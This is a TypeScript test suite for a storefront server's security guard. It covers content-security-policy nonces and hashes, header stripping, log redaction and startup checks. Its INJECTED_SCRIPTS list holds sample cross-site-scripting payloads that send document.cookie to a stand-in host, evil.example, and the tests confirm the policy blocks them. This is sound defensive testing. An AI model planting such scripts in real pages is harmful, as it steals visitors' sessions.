import { readdirSync, readFileSync, statSync } from 'node:fs';
import { fileURLToPath } from 'node:url';

import { contentSecurityPolicy, inlineScriptHashSources } from '@app/storefront-foundation/bff';
import { MediaDelivery } from '@app/storefront-foundation/render';

import { referenceDeployment } from '@app/storefront-foundation/testing';
import { Layer, Context, ConfigProvider, Effect, Exit, FiberSet, Option, Redacted, Result } from 'effect';
import { Digest } from 'effect/crypto';
import { expect, it } from 'effect-rstest';
import { Hono } from 'hono';

import { CORE_MEDIA_PUBLIC_BASE_URL_ENV, storefrontMediaDelivery } from '../../src/bff/core-media-public.ts';
import { exposeNonceToFramework, frameworkNonces } from '../../src/bff/framework-nonce.ts';
import type { NoncedServerConfig } from '../../src/bff/framework-nonce.ts';
import { guardStorefrontRequest, redactMonitors } from '../../src/bff/storefront-guard.ts';
import type { GuardContext, GuardMonitors } from '../../src/bff/storefront-guard.ts';
import { checkStorefrontStartup, collidingSegment } from '../../src/bff/startup-checks.ts';
import { StorefrontStartupRefusedError } from '../../src/bff/startup-refused-error.ts';
import { PAGE_CALL_HARD_LIMIT, RETRY_HEADROOM } from '../../src/bff/page-call-budget.ts';
import { StorefrontSecurity } from '../../src/bff/storefront-security.ts';
import { imageAllowed, inlineScriptVerdicts } from '../support/csp.ts';
import { storefrontWorld } from '../support/world.ts';

type GuardServices = Effect.Services<ReturnType<typeof guardStorefrontRequest>>;

/** The inline scripts the build's own HTML templates hold: the same text in every response of the build. */
const TEMPLATE_SCRIPTS = [
  '<script >\n  window._MODERNJS_ROUTE_MANIFEST = {};\n</script>',
  '<script async>(()=>{"use strict";var e;})()</script>',
];

/** Scripts that content or a visitor got into the page, each beginning as a script of the framework begins. */
const INJECTED_SCRIPTS = [
  '<script>fetch("//evil.example/?c="+document.cookie)</script>',
  '<script>document.currentScript.remove();new Image().src="//evil.example/?c="+document.cookie</script>',
  '<script>(self.$R=self.$R||{});fetch("//evil.example")</script>',
  '<script async>(()=>{"use strict";fetch("//evil.example")})()</script>',
  '<script>window._SSR_DATA = window._SSR_DATA;fetch("//evil.example")</script>',
  '<script >\n  window._MODERNJS_ROUTE_MANIFEST = {};fetch("//evil.example")\n</script>',
];

/** What the framework of the real server renders for the response with this nonce: it writes the nonce on its own per-request scripts. */
const frameworkPage = (nonce: string | undefined): string => {
  const own = nonce === undefined ? '' : ` nonce="${nonce}"`;
  return [
    '<html><head>',
    ...TEMPLATE_SCRIPTS,
    `<script${own}>window._SSR_DATA = {"mode":"stream"}</script>`,
    `<script${own} data-tsr-stream-part="">(self.$R=self.$R||{})["tsr"]=[];</script>`,
    `<script${own}>document.currentScript.remove();/*$tsr-stream-boundary*/</script>`,
    '<script src="/static/js/index.js" async></script></head>',
    `<body><main>${INJECTED_SCRIPTS.join('')}</main></body></html>`,
  ].join('');
};

type Downstream = (request: Request) => Response;

/** Serves a request through the guard, in front of a downstream that answers as the test says; the downstream sees what the framework would. */
const serve = (
  downstream: Downstream,
  init: RequestInit = {},
  path = '/cs',
  configure: (app: Hono) => void = () => {},
  scriptHashes: readonly string[] = [],
) => {
  const world = storefrontWorld({}, undefined, undefined, scriptHashes);
  return Effect.gen(function* serveOnce() {
    const run = yield* FiberSet.makeRuntimePromise<GuardServices>().pipe(
      Effect.provideContext(yield* Layer.build(world.layer)),
    );
    const seen: Request[] = [];
    const app = new Hono();
    configure(app);
    app.use('*', async (context, next) => Option.getOrUndefined(await run(guardStorefrontRequest(context, next))));
    app.all('*', (context) => {
      seen.push(context.req.raw);
      return downstream(context.req.raw);
    });
    const response = yield* Effect.promise(
      async () =>
        await app.request(`https://shop.example.test${path}`, { headers: { host: 'shop.example.test' }, ...init }),
    );
    return { network: world.network, response, seen };
  });
};

const page = (): Response =>
  new Response(frameworkPage(frameworkNonces.getStore()), {
    headers: { 'content-type': 'text/html; charset=UTF-8', etag: '"page"', 'x-powered-by': 'Modern.js' },
  });

it.effect(
  'answers 503 and no 304 when the framework answers 304 whatever it was asked: the backstop is the response itself',
  () =>
    Effect.gen(function* backstop() {
      const { response } = yield* serve(() => new Response(null, { headers: { etag: '"page"' }, status: 304 }));
      expect(response.status).toBe(503);
      expect(response.headers.get('etag')).toBeNull();
      expect(response.headers.get('cache-control')).toBe('no-store');
    }),
);

it.effect(
  'removes every conditional header before the framework sees the request, so it cannot answer 304 from a stale copy',
  () =>
    Effect.gen(function* stripped() {
      const { response, seen } = yield* serve(
        (request) =>
          request.headers.has('if-none-match') || request.headers.has('if-modified-since')
            ? new Response(null, { status: 304 })
            : page(),
        {
          headers: {
            host: 'shop.example.test',
            'if-modified-since': 'Wed, 21 Oct 2015 07:28:00 GMT',
            'if-none-match': '"page"',
          },
        },
      );
      expect(seen).toHaveLength(1);
      expect(response.status).toBe(200);
    }),
);

it.effect(
  'lets the framework answer no part of a page: a range is not passed on and a partial answer is withheld',
  () =>
    Effect.gen(function* wholePagesOnly() {
      const ranged = { headers: { host: 'shop.example.test', range: 'bytes=0-99' } };
      const honouring = yield* serve(
        (request) =>
          request.headers.has('range')
            ? new Response('<html', { headers: { 'content-range': 'bytes 0-4/900' }, status: 206 })
            : page(),
        ranged,
      );
      expect(honouring.response.status).toBe(200);
      expect(honouring.response.headers.get('accept-ranges')).toBeNull();

      const partial = yield* serve(
        () => new Response('<html', { headers: { 'content-range': 'bytes 0-4/900' }, status: 206 }),
        ranged,
      );
      expect(partial.response.status).toBe(503);
      expect(partial.response.headers.get('content-range')).toBeNull();
    }),
);

const templateHashes = Effect.flatMap(Layer.build(Digest.layerWebCrypto), (crypto) =>
  Effect.provideContext(inlineScriptHashSources(TEMPLATE_SCRIPTS.join('')), crypto),
);

it.effect(
  'renders under the nonce of the response and states it in the policy, so the framework writes it itself',
  () =>
    Effect.gen(function* nonced() {
      const rendered: (string | undefined)[] = [];
      const { response } = yield* serve(() => {
        rendered.push(frameworkNonces.getStore());
        return page();
      });
      const policy = response.headers.get('content-security-policy') ?? '';
      const nonce = /'nonce-(?<nonce>[\w-]+)'/u.exec(policy)?.groups?.['nonce'];
      expect(nonce).toMatch(/^[\w-]{22}$/u);
      expect(rendered).toEqual([nonce]);
      expect(policy.split(';').find((part) => part.includes('script-src'))).not.toContain('unsafe-inline');
      expect(frameworkNonces.getStore()).toBeUndefined();
      expect(response.headers.get('etag')).toBeNull();
      expect(response.headers.get('x-powered-by')).toBeNull();
    }),
);

it.effect(
  'leaves the page as the framework wrote it and allows no script that content got into it, whatever it begins with',
  () =>
    Effect.gen(function* attack() {
      const hashes = yield* templateHashes;
      const { response } = yield* serve(page, {}, '/cs', () => {}, hashes);
      const policy = response.headers.get('content-security-policy') ?? '';
      const body = yield* Effect.promise(() => response.text());
      const nonce = /'nonce-(?<nonce>[\w-]+)'/u.exec(policy)?.groups?.['nonce'];
      expect(body).toBe(frameworkPage(nonce));
      const verdicts = yield* inlineScriptVerdicts(policy, body);
      const allowedTexts = verdicts.filter((verdict) => verdict.allowed).map(({ text }) => text);
      const blocked = verdicts.filter((verdict) => !verdict.allowed).map(({ text }) => text);
      expect(verdicts).toHaveLength(TEMPLATE_SCRIPTS.length + 3 + INJECTED_SCRIPTS.length);
      expect(allowedTexts).toHaveLength(TEMPLATE_SCRIPTS.length + 3);
      expect(blocked).toHaveLength(INJECTED_SCRIPTS.length);
      for (const text of blocked) {
        expect(text).toContain('evil.example');
      }
      expect(response.headers.get('content-length')).toBeNull();
    }),
);

it.effect('does not reuse a nonce: every response has its own', () =>
  Effect.gen(function* fresh() {
    const first = yield* serve(page);
    const second = yield* serve(page);
    expect(first.response.headers.get('content-security-policy')).not.toBe(
      second.response.headers.get('content-security-policy'),
    );
  }),
);

it.effect('answers the framework’s render of each request with the nonce of that request only', () =>
  Effect.gen(function* perRequest() {
    const config: NoncedServerConfig & { security: { crossorigin?: boolean } } = { security: { crossorigin: true } };
    exposeNonceToFramework(config);
    expect(config.security.nonce).toBeUndefined();
    expect(config.security.crossorigin).toBe(true);
    const readSoon = async () => {
      await Promise.resolve();
      return config.security.nonce;
    };
    const renderOf = (nonce: string) => Effect.promise(() => frameworkNonces.run(nonce, readSoon));
    expect(yield* Effect.all([renderOf('one'), renderOf('two')], { concurrency: 2 })).toEqual(['one', 'two']);
    expect(config.security.nonce).toBeUndefined();
  }),
);

it.effect('lets the framework serve its own assets without resolving a host, keeping their caching and validator', () =>
  Effect.gen(function* asset() {
    const { network, response, seen } = yield* serve(
      () =>
        new Response('console.log(1)', {
          headers: {
            'cache-control': 'public, max-age=31536000, immutable',
            'content-type': 'text/javascript',
            etag: '"abc"',
            'x-powered-by': 'Modern.js',
          },
        }),
      { headers: { host: 'shop.example.test', 'if-none-match': '"abc"' } },
      '/static/js/index.js',
    );
    expect(network.seen).toEqual([]);
    expect(seen[0]?.headers.get('if-none-match')).toBe('"abc"');
    expect(response.status).toBe(200);
    expect(response.headers.get('cache-control')).toBe('public, max-age=31536000, immutable');
    expect(response.headers.get('etag')).toBe('"abc"');
    expect(response.headers.get('x-content-type-options')).toBe('nosniff');
    expect(response.headers.get('x-powered-by')).toBeNull();
    expect(response.headers.get('strict-transport-security')).toContain('max-age=');
  }),
);

it.effect('gives a reserved path of the deployment the safe headers and resolves no host for it', () =>
  Effect.gen(function* reserved() {
    const { network, response } = yield* serve(
      () => new Response('ok', { headers: { 'content-type': 'text/plain', 'x-powered-by': 'Modern.js' } }),
      {},
      '/health',
    );
    expect(network.seen).toEqual([]);
    expect(response.status).toBe(200);
    expect(response.headers.get('cache-control')).toBe('no-store');
    expect(response.headers.get('x-powered-by')).toBeNull();
  }),
);

/** A context the way Hono's is once `next()` has returned: a response only takes effect when it is assigned. */
const fakeContext = (monitors?: GuardMonitors) => {
  const state = { response: new Response('rendered', { status: 200 }) };
  const context: GuardContext = {
    get: () => monitors,
    req: { raw: new Request('https://shop.example.test/cs', { headers: { host: 'shop.example.test' } }) },
    get res() {
      return state.response;
    },
    set res(next) {
      if (next !== null) {
        state.response = next;
      }
    },
    set: () => {},
  };
  return { context, state };
};

it.effect('answers 503 when the framework rejects, and the rejection is not a defect of the server', () =>
  Effect.gen(function* rejected() {
    const world = storefrontWorld();
    const { context, state } = fakeContext();
    const answer = yield* guardStorefrontRequest(context, () => Promise.reject(new Error('render exploded'))).pipe(
      Effect.provideContext(yield* Layer.build(world.layer)),
      Effect.exit,
    );
    expect(Exit.isSuccess(answer) && Option.isNone(answer.value)).toBe(true);
    expect(state.response.status).toBe(503);
    expect(state.response.headers.get('cache-control')).toBe('no-store');
    expect(yield* Effect.promise(() => state.response.text())).not.toContain('render exploded');
  }),
);

it.effect('redacts what the framework logs about a request before its logger sees it', () =>
  Effect.gen(function* logged() {
    const lines: unknown[][] = [];
    const level = (message: string, ...args: unknown[]) => {
      lines.push([message, ...args]);
    };
    const monitors: GuardMonitors = { debug: level, error: level, info: level, trace: level, warn: level };
    const world = storefrontWorld();
    const { context } = fakeContext(monitors);
    yield* guardStorefrontRequest(context, () => Promise.resolve()).pipe(
      Effect.provideContext(yield* Layer.build(world.layer)),
    );
    monitors.error(
      'Server Error - EINTER, error = %s, req.url = %s, req.headers = %o',
      'boom with Bearer sekret-token',
      'https://shop.example.test/storefront/v1/retail-profiles/0198c000-0000-7000-8000-0000000000aa/addresses',
      { accept: 'text/html', authorization: 'Bearer abc', 'ontos-customer-session': 'sess', 'x-csrf-token': 'v1.t' },
    );
    expect(lines).toEqual([
      [
        'Server Error - EINTER, error = %s, req.url = %s, req.headers = %o',
        'boom with Bearer [REDACTED]',
        'https://shop.example.test/storefront/v1/retail-profiles/:id/addresses',
        {
          accept: 'text/html',
          authorization: '[REDACTED]',
          'ontos-customer-session': '[REDACTED]',
          'x-csrf-token': '[REDACTED]',
        },
      ],
    ]);
    redactMonitors(monitors, [Redacted.make('sekret-token')]);
    monitors.warn('with sekret-token');
    expect(lines.at(-1)).toEqual(['with [REDACTED]']);
  }),
);

const homepageUsesOf = (count: number) =>
  Array.from({ length: count }, (_, index) => ({ scope: { kind: 'TENANT' } as const, useKey: `use-${index}` }));

const startupWith = (count: number) =>
  Effect.flatMap(Layer.build(referenceDeployment({ homepageUses: homepageUsesOf(count) })), (services) =>
    Effect.provideContext(checkStorefrontStartup, services),
  ).pipe(Effect.result);

it.effect('refuses to start a deployment whose fullest page cannot be read inside a page’s call budget', () =>
  Effect.gen(function* budget() {
    const fits = Math.floor((PAGE_CALL_HARD_LIMIT - RETRY_HEADROOM - 3) / 3);
    expect(Result.isSuccess(yield* startupWith(fits))).toBe(true);
    const refused = yield* startupWith(fits + 1);
    expect(Result.isFailure(refused) && refused.failure).toBeInstanceOf(StorefrontStartupRefusedError);
  }),
);

it('finds a language segment that the framework’s own paths would hide', () => {
  expect(collidingSegment(['cs', 'en'])).toBeUndefined();
  expect(collidingSegment(['cs', 'static'])).toBe('static');
  expect(collidingSegment(['upload'])).toBe('upload');
});

const filesUnder = (directory: string): string[] =>
  readdirSync(directory).flatMap((name) => {
    const path = `${directory}/${name}`;
    if (statSync(path).isDirectory()) {
      return filesUnder(path);
    }
    return /\.(?:ts|tsx|mts)$/u.test(name) ? [path] : [];
  });

it('imports nothing of the test doubles into the deployed server or its source', () => {
  const root = fileURLToPath(new URL('../../', import.meta.url));
  const sources = ['src', 'server'].flatMap((directory) => filesUnder(`${root}${directory}`));
  expect(sources.length).toBeGreaterThan(0);
  const offenders = sources.filter((file) => /@app\/storefront-foundation\/testing/u.test(readFileSync(file, 'utf-8')));
  expect(offenders).toEqual([]);
});

const fixture = (name: string) =>
  readFileSync(fileURLToPath(new URL(`../fixtures/${name}.txt`, import.meta.url)), 'utf-8');

it.effect(
  'lets exactly the scripts of the real framework’s page run under the policy, and not one that content added',
  () =>
    Effect.gen(function* realPage() {
      // `modern-ssr-homepage.txt` is what the real Modern.js server rendered for this application (built, then served, with
      // the guard's nonce in the framework's configuration), the nonce of that response standing as `NONCE`;
      // `modern-template-homepage.txt` is the HTML template of the same build, the one the guard reads its hashes from.
      // A framework upgrade that adds an inline script the framework does not nonce or the template does not hold fails here.
      const rendered = fixture('modern-ssr-homepage');
      const policy = contentSecurityPolicy({
        scriptHashes: yield* inlineScriptHashSources(fixture('modern-template-homepage')).pipe(
          Effect.provideContext(yield* Layer.build(Digest.layerWebCrypto)),
        ),
        scriptNonce: 'NONCE',
      });
      const real = yield* inlineScriptVerdicts(policy, rendered);
      expect(real.length).toBeGreaterThanOrEqual(5);
      expect(real.filter((verdict) => !verdict.allowed)).toEqual([]);
      const attacked = yield* inlineScriptVerdicts(
        policy,
        rendered.replace('</main>', `${INJECTED_SCRIPTS.join('')}</main>`),
      );
      expect(attacked.filter((verdict) => !verdict.allowed)).toHaveLength(INJECTED_SCRIPTS.length);
      const withoutNonce = yield* inlineScriptVerdicts(policy, rendered.replaceAll(' nonce="NONCE"', ''));
      expect(withoutNonce.filter((verdict) => !verdict.allowed).length).toBeGreaterThanOrEqual(3);
    }),
);

const mediaDeployment = (base?: string) => {
  const env: Record<string, string> = base === undefined ? {} : { [CORE_MEDIA_PUBLIC_BASE_URL_ENV]: base };
  return Effect.gen(function* started() {
    const services = yield* Layer.build(Layer.merge(StorefrontSecurity.layer, storefrontMediaDelivery));
    const security = Context.get(services, StorefrontSecurity);
    const delivery = Context.get(services, MediaDelivery);
    const state = yield* delivery.stateOf({
      assetId: '00000000-0000-4000-8000-000000000070',
      publicId: '00000000-0000-4000-8000-000000000080',
    });
    return { policy: contentSecurityPolicy(security), state };
  }).pipe(Effect.provideService(ConfigProvider.ConfigProvider, ConfigProvider.fromEnv({ env })));
};

it.effect('allows images of the stated Media base and of no other origin, and delivers below it', () =>
  Effect.gen(function* stated() {
    const { policy, state } = yield* mediaDeployment('https://api.example.test/shell-super-app-api');
    expect(state).toEqual({
      kind: 'DELIVERED',
      src: 'https://api.example.test/shell-super-app-api/core/media/public/00000000-0000-4000-8000-000000000080',
    });
    const origin = 'https://shop.example.test';
    expect(state.kind === 'DELIVERED' && imageAllowed(policy, origin, state.src)).toBe(true);
    expect(imageAllowed(policy, origin, 'https://evil.example/x.png')).toBe(false);
  }),
);

it.effect('delivers no Media and widens no policy when no base is stated', () =>
  Effect.gen(function* unstated() {
    const { policy, state } = yield* mediaDeployment();
    expect(state).toEqual({ kind: 'BLOCKED_UPSTREAM' });
    expect(policy).toContain("img-src 'self' data:;");
  }),
);

it.effect('does not start with a Media base a browser could not be given', () =>
  Effect.gen(function* invalid() {
    for (const base of [
      'http://api.example.test/api',
      'https://user:secret@api.example.test/api',
      'https://api.example.test/api?key=1',
      'not a url',
    ]) {
      const exit = yield* Effect.exit(mediaDeployment(base));
      expect(Exit.isFailure(exit)).toBe(true);
      expect(String(exit)).not.toContain('secret');
    }
  }),
);
